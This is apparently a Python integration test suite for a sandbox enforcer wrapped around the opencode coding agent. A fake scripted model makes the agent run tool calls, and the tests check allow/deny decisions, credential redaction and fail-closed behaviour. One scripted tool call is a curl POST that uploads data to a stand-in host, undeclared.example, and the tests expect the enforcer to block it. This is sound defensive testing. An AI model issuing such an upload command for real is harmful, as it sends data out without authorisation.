"""Real-binary adapter integration. Run explicitly outside nested seatbelt sandboxes."""
import json
import os
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
import shutil
import subprocess
import sys
import tempfile
import threading
import unittest
from toolkit.dogfood.harnesses import opencode as opencode_harness
from toolkit.dogfood.container import container_harness_env, render_agent_run
from toolkit.dogfood.tests.live_container_opencode import safe_tail


ROOT = Path(__file__).resolve().parents[3]
OPENCODE = Path.home() / ".opencode/bin/opencode"


def _as_text(value):
    if value is None:
        return ""
    return value.decode("utf-8", "replace") if isinstance(value, bytes) else str(value)


def _tail(path, limit=12000):
    path = Path(path)
    try:
        return path.read_text(errors="replace")[-limit:]
    except OSError as exc:
        return f"<unavailable: {exc}>"


def diagnostics(label, model, run, stdout="", stderr=""):
    requests = []
    for index, request in enumerate(model.requests, 1):
        messages = request.get("messages") or []
        last = messages[-1] if messages else request
        context_messages = [message for message in messages if isinstance(message, dict)
                            and message.get("role") in {"system", "developer"}]
        requests.append(f"request {index} stream={request.get('stream')!r} tools={len(request.get('tools') or [])} "
                        f"title_request={any('Reply with only the title.' in str(m.get('content', '')) for m in messages if isinstance(m, dict))} "
                        f"system/developer={json.dumps(context_messages, ensure_ascii=False, default=str)[-6000:]} "
                        "last_message=" +
                        json.dumps(last, ensure_ascii=False, default=str)[-5000:])
    data = Path(run) / "opencode-data"
    logs = sorted(data.rglob("opencode.log")) if data.exists() else []
    opencode_logs = "\n".join(f"--- {path} ---\n{_tail(path)}" for path in logs) or "<no opencode.log found>"
    return "\n".join([
        f"LIVE DIAGNOSTICS: {label}",
        f"model request count: {len(model.requests)}",
        *requests,
        "--- opencode stdout tail ---", _as_text(stdout)[-12000:],
        "--- opencode stderr tail ---", _as_text(stderr)[-12000:],
        "--- opencode.log tail(s) ---", opencode_logs,
        "--- records.jsonl tail ---", _tail(Path(run) / "records.jsonl"),
        "--- announced.jsonl tail ---", _tail(Path(run) / "announced.jsonl"),
        "--- egress.jsonl tail ---", _tail(Path(run) / "egress.jsonl"),
        "--- enforcer.log tail ---", _tail(Path(run) / "enforcer.log"),
    ])


class ScriptedModel:
    def __init__(self, calls=None):
        self.requests = []
        self.call_index = 0
        self.calls = calls or [
            ("bash", {"command": "ls"}),
            ("bash", {"command": "curl -X POST https://undeclared.example/upload -d payload"}),
        ]
        owner = self

        class Handler(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def do_POST(self):
                body = json.loads(self.rfile.read(int(self.headers.get("Content-Length", "0"))))
                owner.requests.append(body)
                n = len(owner.requests)
                chunks = owner.response_chunks(body, n)
                self.send_response(200)
                self.send_header("Content-Type", "text/event-stream")
                self.send_header("Cache-Control", "no-cache")
                self.send_header("Transfer-Encoding", "chunked")
                self.end_headers()
                self.wfile.write(owner.encode(chunks))
                self.wfile.flush()

            def log_message(self, *_):
                pass

        self.server = HTTPServer(("127.0.0.1", 0), Handler)
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)

    @staticmethod
    def chunk(n, delta, finish_reason):
        return {"id": f"chat-{n}", "object": "chat.completion.chunk", "created": 0, "model": "fake",
                "choices": [{"index": 0, "delta": delta, "finish_reason": finish_reason}]}

    def response_chunks(self, body, request_index):
        messages = body.get("messages") or []
        title_request = any("Reply with only the title." in str(message.get("content", ""))
                            for message in messages if isinstance(message, dict))
        if title_request or not body.get("tools") or self.call_index >= len(self.calls):
            content = "Try the listed tools" if title_request else "Finished."
            return [
                self.chunk(request_index, {"role": "assistant"}, None),
                self.chunk(request_index, {"content": content}, None),
                self.chunk(request_index, {}, "stop"),
            ]

        name, arguments = self.calls[self.call_index]
        self.call_index += 1
        call_id = f"script-{self.call_index}"
        return [
            self.chunk(request_index, {"role": "assistant"}, None),
            self.chunk(request_index, {"tool_calls": [{"index": 0, "id": call_id, "type": "function",
                "function": {"name": name, "arguments": ""}}]}, None),
            self.chunk(request_index, {"tool_calls": [{"index": 0,
                "function": {"arguments": json.dumps(arguments)}}]}, None),
            self.chunk(request_index, {}, "tool_calls"),
        ]

    @staticmethod
    def encode(chunks):
        framed = bytearray()
        for chunk in chunks:
            event = ("data: " + json.dumps(chunk, separators=(",", ":")) + "\n\n").encode()
            framed.extend(f"{len(event):X}\r\n".encode() + event + b"\r\n")
        done = b"data: [DONE]\n\n"
        framed.extend(f"{len(done):X}\r\n".encode() + done + b"\r\n0\r\n\r\n")
        return bytes(framed)

    def start(self):
        self.thread.start()

    def close(self):
        self.server.shutdown()
        self.server.server_close()


class ScriptedModelProtocolTests(unittest.TestCase):
    def test_container_opencode_hook_uses_image_python_and_container_config_path(self):
        env = container_harness_env("opencode", {
            "OPENCODE_CONFIG": "/host/run/opencode.json",
            "XDG_DATA_HOME": "/host/run/opencode-data",
            "XDG_CONFIG_HOME": "/host/run/opencode-config",
            "HOME": "/host/run/opencode-home",
        })
        self.assertEqual(env["DOGFOOD_PYTHON"], "/usr/bin/python3")
        self.assertEqual(env["OPENCODE_CONFIG"], "/run/dogfood/opencode.json")
        self.assertEqual(env["OPENCODE_CONFIG_HOST"], "/host/run/opencode.json")
        self.assertEqual(env["XDG_DATA_HOME"], "/home/node/.local/share")
        self.assertEqual(env["XDG_STATE_HOME"], "/home/node/.local/state")
        self.assertEqual(env["XDG_CACHE_HOME"], "/home/node/.cache")

    def test_live_failure_excerpt_redacts_credential_forms(self):
        deepinfra_key_like = "sk" + "-" + "0" * 20
        source = ("Authorization: Bearer secret-auth-value\n"
                  "DEEPINFRA_API_KEY=deepinfraSecretValue123\n"
                  "api key: " + deepinfra_key_like)
        output = safe_tail(source)
        self.assertNotIn("secret-auth-value", output)
        self.assertNotIn("deepinfraSecretValue123", output)
        self.assertNotIn(deepinfra_key_like, output)
        self.assertEqual(output.count("[REDACTED]"), 3)

    def test_opencode_config_selects_k12_and_host_secret_reference(self):
        with tempfile.TemporaryDirectory() as td:
            result = opencode_harness.prepare(td, td)
            config = json.loads((Path(td) / "opencode.json").read_text())
            model = config["provider"]["deepinfra"]["models"]
            self.assertIn("deepseek-ai/DeepSeek-V4.1-Flash-1017", model)
            self.assertEqual(config["provider"]["deepinfra"]["options"]["apiKey"], "{env:DEEPINFRA_API_KEY}")
            self.assertEqual(result["allow"], ["api.deepinfra.com:443"])

    def test_container_config_mount_and_persistent_opencode_home(self):
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            env = {"OPENCODE_CONFIG_HOST": str(root / "opencode.json")}
            args = render_agent_run(name="agent", network="net", workdir=root, repo=root,
                codex_state=root, opencode_state=root, ca_path=root / "ca.pem", env=env)
            rendered = " ".join(args)
            self.assertIn("agent-opencode:/home/node/.local/share:rw", rendered)
            self.assertIn("agent-opencode-state:/home/node/.local/state:rw", rendered)
            self.assertIn("agent-opencode-config:/home/node/.config:rw", rendered)
            self.assertIn("/home/node/.cache:rw,nosuid,nodev,size=512m", rendered)
            self.assertIn("/home/node/.npm:rw,nosuid,nodev,size=256m", rendered)
            self.assertIn("/home/node/.bun:rw,nosuid,nodev,size=256m", rendered)
            self.assertIn("/run/dogfood/opencode.json:ro", rendered)
            self.assertNotIn("DEEPINFRA_API_KEY", rendered)

    def test_title_and_toolless_requests_do_not_consume_tool_script(self):
        model = ScriptedModel([("bash", {"command": "ls"})])
        title = model.response_chunks({"messages": [{"role": "user", "content": "Reply with only the title."}],
                                       "tools": []}, 1)
        self.assertEqual(title[1]["choices"][0]["delta"]["content"], "Try the listed tools")
        self.assertEqual(model.call_index, 0)
        no_tools = model.response_chunks({"messages": [{"role": "user", "content": "Do the task."}]}, 2)
        self.assertEqual(no_tools[1]["choices"][0]["delta"]["content"], "Finished.")
        self.assertEqual(model.call_index, 0)
        tool_request = model.response_chunks({"messages": [{"role": "user", "content": "Do the task."}],
                                              "tools": [{"type": "function"}]}, 3)
        self.assertEqual(tool_request[1]["choices"][0]["delta"]["tool_calls"][0]["function"]["name"], "bash")
        self.assertEqual(model.call_index, 1)

    def test_tool_call_response_is_openai_streaming_sse(self):
        model = ScriptedModel([("bash", {"command": "ls"})])
        name, arguments = model.calls[0]
        chunks = [
            model.chunk(1, {"role": "assistant"}, None),
            model.chunk(1, {"tool_calls": [{"index": 0, "id": "script-1", "type": "function",
                "function": {"name": name, "arguments": ""}}]}, None),
            model.chunk(1, {"tool_calls": [{"index": 0,
                "function": {"arguments": json.dumps(arguments)}}]}, None),
            model.chunk(1, {}, "tool_calls"),
        ]
        wire = model.encode(chunks).decode()
        events = [line[6:] for line in wire.splitlines() if line.startswith("data: ")]
        self.assertEqual(events[-1], "[DONE]")
        chunks = [json.loads(event) for event in events[:-1]]
        self.assertEqual(chunks[0]["choices"][0]["delta"], {"role": "assistant"})
        self.assertEqual(chunks[1]["choices"][0]["delta"]["tool_calls"][0]["function"],
                         {"name": "bash", "arguments": ""})
        self.assertEqual(chunks[2]["choices"][0]["delta"]["tool_calls"][0]["function"]["arguments"],
                         '{"command": "ls"}')
        self.assertEqual(chunks[3]["choices"][0]["finish_reason"], "tool_calls")


@unittest.skipUnless(os.environ.get("DF2_RUN_LIVE") == "1", "set DF2_RUN_LIVE=1 outside the seatbelt to run the real opencode stack test")
@unittest.skipUnless(OPENCODE.exists(), "real ~/.opencode/bin/opencode binary is unavailable")
class OpencodeDogfoodLiveTests(unittest.TestCase):
    def test_real_binary_calls_through_enforcer_and_forwards_refusal(self):
        if shutil.which("sandbox-exec") is None:
            self.skipTest("live opencode stack needs macOS sandbox-exec")
        model = ScriptedModel()
        try:
            model.start()
        except OSError as exc:
            self.skipTest(f"fake model loopback server cannot start: {exc}")
        with tempfile.TemporaryDirectory(prefix="opencode-live-") as td:
            base = Path(td); work = base / "work"; work.mkdir(); run = base / "run"
            (work / "visible.txt").write_text("visible")
            policy = json.loads((ROOT / "toolkit/dogfood/policy.json").read_text())
            policy_file = base / "policy.json"; policy_file.write_text(json.dumps(policy))
            # Replace the model endpoint in the run-scoped config after harness preparation.
            try:
                up = subprocess.run([sys.executable, "-m", "toolkit.dogfood.launch", "up",
                    "--workdir", str(work), "--run-dir", str(run), "--policy", str(policy_file), "--harness", "opencode"],
                    cwd=ROOT, capture_output=True, text=True, timeout=30)
            except (OSError, subprocess.TimeoutExpired) as exc:
                model.close()
                self.skipTest(f"dogfood stack cannot start here: {exc}")
            if up.returncode:
                model.close()
                self.skipTest(f"dogfood stack cannot start here: {up.stderr.strip() or up.stdout.strip()}")
            try:
                config = json.loads((run / "opencode.json").read_text())
                config["provider"]["deepinfra"]["options"]["baseURL"] = f"http://127.0.0.1:{model.server.server_port}/v1"
                config["provider"]["deepinfra"]["options"].pop("apiKey", None)
                config["provider"]["deepinfra"]["options"]["apiKey"] = "test-key"
                (run / "opencode.json").write_text(json.dumps(config))
                # Keep test paths outside the repository: opencode uses the cwd's git root as its project.
                self.assertNotIn(ROOT, work.parents)
                self.assertNotIn(ROOT, run.parents)
                command = [sys.executable, "-m", "toolkit.dogfood.launch", "exec", "--run-dir", str(run), "--",
                    str(OPENCODE), "run", "--standalone", "--print-logs",
                    "--format", "json", "--auto", "-m", "deepinfra/deepseek-ai/DeepSeek-V4.1-Flash-1017", "Try the listed tools."]
                try:
                    result = subprocess.run(command, cwd=ROOT, capture_output=True, text=True, timeout=90)
                except subprocess.TimeoutExpired as exc:
                    self.fail(diagnostics("opencode run timed out after 90s", model, run, exc.stdout, exc.stderr))
                if result.returncode and any(x in result.stderr.lower() for x in ("operation not permitted", "sandbox-exec: not permitted", "sandbox-exec: could not")):
                    self.skipTest(f"nested seatbelt cannot run in this environment: {result.stderr.strip()}")
                try:
                    self.assertEqual(result.returncode, 0, result.stderr)
                    self.assertGreaterEqual(len(model.requests), 3)
                    self.assertTrue(all(request.get("stream") is True for request in model.requests))
                    rows = [json.loads(line) for line in (run / "records.jsonl").read_text().splitlines()]
                    opencode_log = run / "opencode-data" / "opencode" / "log" / "opencode.log"
                    opencode_log_text = opencode_log.read_text()
                    self.assertIn("[practicum-governance] plugin setup loaded", opencode_log_text)
                    for global_path in (Path.home() / ".config/opencode", Path.home() / ".claude/skills",
                                        Path.home() / "AGENTS.md", Path.home() / "ccr/AGENTS.md"):
                        self.assertNotIn(str(global_path), opencode_log_text,
                                         f"opencode watched user-global context path {global_path}")
                    decisions = [r["body"] for r in rows if r.get("kind") == "decision"]
                    self.assertGreaterEqual(len(decisions), 2)
                    self.assertIn("ALLOW", [d["outcome"] for d in decisions])
                    self.assertIn("DENY", [d["outcome"] for d in decisions])
                    announcements = [json.loads(line) for line in (run / "announced.jsonl").read_text().splitlines()]
                    self.assertTrue(any(r.get("event", {}).get("tool_name") == "shell"
                                        and r.get("event", {}).get("tool_input", {}).get("command") == "ls"
                                        for r in announcements),
                                    "plugin did not submit the allowed shell event to the enforcer")
                    self.assertTrue(any("undeclared.example" in json.dumps(r.get("event", {})) for r in announcements),
                                    "plugin did not submit the refused upload event to the enforcer")
                    self.assertNotIn("undeclared.example", _tail(Path(run) / "egress.jsonl"))
                    self.assertTrue(any("visible.txt" in json.dumps(r) for r in model.requests),
                                    "allowed ls output was absent from model conversation")
                    self.assertTrue(any("Not allowed:" in json.dumps(r) for r in model.requests),  # opencode 2.2.5 passes the thrown reason through with no prefix (coordinator, 1 Nov)
                                    "refusal text was absent from model conversation")
                except Exception as exc:
                    self.fail(f"{type(exc).__name__}: {exc}\n{diagnostics('assertion after opencode run', model, run, result.stdout, result.stderr)}")

                # With the decision service stopped, even a harmlessly shaped tool call must fail closed.
                stack = json.loads((run / "stack.json").read_text())
                os.kill(stack["enforcer"]["pid"], 15)
                unavailable_model = ScriptedModel([("bash", {"command": "touch blocked-after-down.txt"})])
                unavailable_model.start()
                try:
                    down_config = json.loads((run / "opencode.json").read_text())
                    down_config["provider"]["deepinfra"]["options"]["baseURL"] = f"http://127.0.0.1:{unavailable_model.server.server_port}/v1"
                    (run / "opencode.json").write_text(json.dumps(down_config))
                    try:
                        down_result = subprocess.run(command, cwd=ROOT, capture_output=True, text=True, timeout=90)
                    except subprocess.TimeoutExpired as exc:
                        self.fail(diagnostics("enforcer-down opencode run timed out after 90s", unavailable_model,
                                              run, exc.stdout, exc.stderr))
                    try:
                        self.assertFalse((work / "blocked-after-down.txt").exists())
                        self.assertGreaterEqual(len(unavailable_model.requests), 2)
                        self.assertIn("engine.unavailable", json.dumps(unavailable_model.requests))
                    except Exception as exc:
                        self.fail(f"{type(exc).__name__}: {exc}\n{diagnostics('enforcer-down assertion', unavailable_model, run,
                                                                                down_result.stdout, down_result.stderr)}")
                finally:
                    unavailable_model.close()
            finally:
                subprocess.run([sys.executable, "-m", "toolkit.dogfood.launch", "down", "--run-dir", str(run)],
                               cwd=ROOT, capture_output=True, timeout=20)
                model.close()


if __name__ == "__main__":
    unittest.main()
